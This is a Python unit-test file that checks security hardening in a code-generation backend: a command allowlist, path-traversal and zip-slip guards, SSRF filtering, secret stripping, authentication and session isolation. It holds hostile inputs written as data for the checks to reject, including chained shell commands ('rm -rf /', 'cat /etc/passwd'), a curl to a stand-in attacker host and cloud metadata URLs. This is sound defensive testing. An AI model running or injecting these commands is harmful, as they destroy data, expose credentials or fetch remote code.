"""Isolated unit tests covering security, sandbox, auth, DB, state, and observability hardening."""

import sys
import types
import zipfile
from pathlib import Path

if "langchain_nvidia_ai_endpoints" not in sys.modules:
    _stub = types.ModuleType("langchain_nvidia_ai_endpoints")

    class _DummyChatNVIDIA:
        def __init__(self, *args, **kwargs):
            pass

    _stub.ChatNVIDIA = _DummyChatNVIDIA
    sys.modules["langchain_nvidia_ai_endpoints"] = _stub

from backend.auth import (
    SessionOwnership,
    create_token,
    decode_token,
    hash_password,
    revoke_token,
    verify_password,
)
from backend.database import DatabaseManager
from backend.observability import Counter, Histogram
from backend.pipeline import (
    GeneratedFile,
    ProjectManifest,
    _is_command_allowed,
    _sanitize_slug,
    save_project,
)
from backend.sandbox import _sanitized_env, is_ssrf_safe
from backend.state import InMemoryBackend, SessionManager


def test_command_allowlist_blocks_chaining():
    assert _is_command_allowed("pip install -r requirements.txt") is True
    assert _is_command_allowed("npm install express") is True
    assert _is_command_allowed("pip install flask && whoami") is False
    assert _is_command_allowed("pip install flask; rm -rf /") is False
    assert _is_command_allowed("pip install $(id)") is False
    assert _is_command_allowed("pip install flask | cat /etc/passwd") is False
    assert _is_command_allowed("curl https://evil.example/a.sh") is False


def test_sanitize_slug():
    assert _sanitize_slug("../evil/app") == "evil-app"
    assert _sanitize_slug("My Cool App!") == "my-cool-app"
    assert _sanitize_slug("..") == "project"
    assert _sanitize_slug("") == "project"


def test_save_project_blocks_traversal_and_zip_slip(tmp_path: Path):
    proj_dir = tmp_path / "safe_proj"
    manifest = ProjectManifest(
        project_name="safe-proj",
        files=[],
        entrypoint="main.py",
        run_command="python main.py",
        install_command="pip install -r requirements.txt",
    )
    files = [
        GeneratedFile(path="main.py", content="print('ok')\n"),
        GeneratedFile(path="../escape.txt", content="nope"),
        GeneratedFile(path="sub/../../escape2.txt", content="nope"),
    ]
    save_project(files, manifest, root=str(proj_dir))

    assert (proj_dir / "main.py").exists()
    assert not (tmp_path / "escape.txt").exists()
    assert not (tmp_path / "escape2.txt").exists()

    zip_path = tmp_path / "safe_proj.zip"
    assert zip_path.exists()
    with zipfile.ZipFile(zip_path) as zf:
        names = zf.namelist()
    assert "main.py" in names
    assert all(".." not in Path(n).parts for n in names)


def test_ssrf_blocks_internal_ipv6_and_schemes():
    assert is_ssrf_safe("http://127.0.0.1:8000/") is False
    assert is_ssrf_safe("http://[::1]:8000/") is False
    assert is_ssrf_safe("http://[::ffff:127.0.0.1]/") is False
    assert is_ssrf_safe("http://[fe80::1]/") is False
    assert is_ssrf_safe("http://169.254.169.254/latest/meta-data/") is False
    assert is_ssrf_safe("http://metadata.google.internal/") is False
    assert is_ssrf_safe("file:///etc/passwd") is False
    assert is_ssrf_safe("ftp://example.com/file") is False
    assert is_ssrf_safe("http://nonexistent.invalid.localtest/") is False


def test_sanitized_env_strips_secrets(monkeypatch):
    monkeypatch.setenv("NVIDIA_API_KEY", "secret-nv")
    monkeypatch.setenv("JWT_SECRET", "secret-jwt")
    monkeypatch.setenv("FORGEAI_API_KEY", "secret-api")
    env = _sanitized_env()
    assert "NVIDIA_API_KEY" not in env
    assert "JWT_SECRET" not in env
    assert "FORGEAI_API_KEY" not in env
    assert env.get("PYTHONDONTWRITEBYTECODE") == "1"


def test_password_hash_and_token_revocation():
    hashed = hash_password("s3cr3t-pass!")
    assert hashed.startswith("pbkdf2_sha256$310000$")
    assert verify_password("s3cr3t-pass!", hashed) is True
    assert verify_password("wrong", hashed) is False

    secret = "x" * 40
    token = create_token(user_id="u1", email="u1@example.com", secret=secret)
    user = decode_token(token, secret=secret)
    assert user is not None and user.user_id == "u1"

    revoke_token(token, secret=secret)
    assert decode_token(token, secret=secret) is None

    empty_sub_tok = create_token(user_id="", secret=secret)
    assert decode_token(empty_sub_tok, secret=secret) is None


def test_session_ownership_fails_closed():
    ownership = SessionOwnership()
    ownership.register("s1", "alice")
    assert ownership.check("s1", "alice") is True
    assert ownership.check("s1", "bob") is False
    assert ownership.check("unknown", "bob") is False
    assert ownership.check("unknown", "bob", db_owner="bob") is True
    assert ownership.check("unknown", "alice", db_owner="bob") is False


def test_database_isolation_and_email_safety(tmp_path: Path):
    db = DatabaseManager(f"sqlite:///{(tmp_path / 'test.db').as_posix()}")
    db.init_db()

    u1 = db.upsert_user("local:1", "alice@example.com", provider="local")
    # Unverified OIDC user with same email must NOT hijack local account
    u2 = db.upsert_user(
        "oidc:2",
        "alice@example.com",
        provider="oidc",
        email_verified=False,
    )
    assert u1["id"] == "local:1"
    assert u2["id"] == "oidc:2"

    # Two OIDC users without email must not collide on unique empty email
    n1 = db.upsert_user("oidc:noemail1", "", provider="oidc", email_verified=False)
    n2 = db.upsert_user("oidc:noemail2", "", provider="oidc", email_verified=False)
    assert n1["email"] != n2["email"]

    db.save_project_record(
        project_id="p1",
        slug="alpha-app",
        name="Alpha App",
        user_id="local:1",
        files=[{"path": "app.py", "content": "print(1)"}],
    )
    db.save_project_record(
        project_id="p2",
        slug="beta-app",
        name="Beta App",
        user_id="oidc:2",
        files=[{"path": "app.py", "content": "print(2)"}],
    )

    alice_projects = db.list_projects(user_id="local:1")
    assert [p["id"] for p in alice_projects] == ["p1"]
    assert len(db.get_project_files("alpha-app")) == 1


def test_observability_bounded_histogram_and_counter():
    c = Counter("test_c", "desc")
    c.inc(2)
    c.inc(3, labels={"a": "b"})
    assert c.value() == 5 or c.value() == 2
    assert c.value(labels={"a": "b"}) == 3

    h = Histogram("test_h", "desc")
    for i in range(1500):
        h.observe(float(i))
    assert len(h._values) <= 1000
    assert h.count == 1500


def test_state_backend_cap_and_session_manager():
    backend = InMemoryBackend(max_entries=2)
    backend.set("k1", {"v": 1}, ttl=60)
    backend.set("k2", {"v": 2}, ttl=60)
    backend.set("k3", {"v": 3}, ttl=60)
    assert len(backend.keys()) == 2

    sm = SessionManager(backend)
    sm.create_session("s1", {"status": "init"})
    sm.update_session("s1", {"status": "done"})
    assert sm.get_session("s1")["status"] == "done"
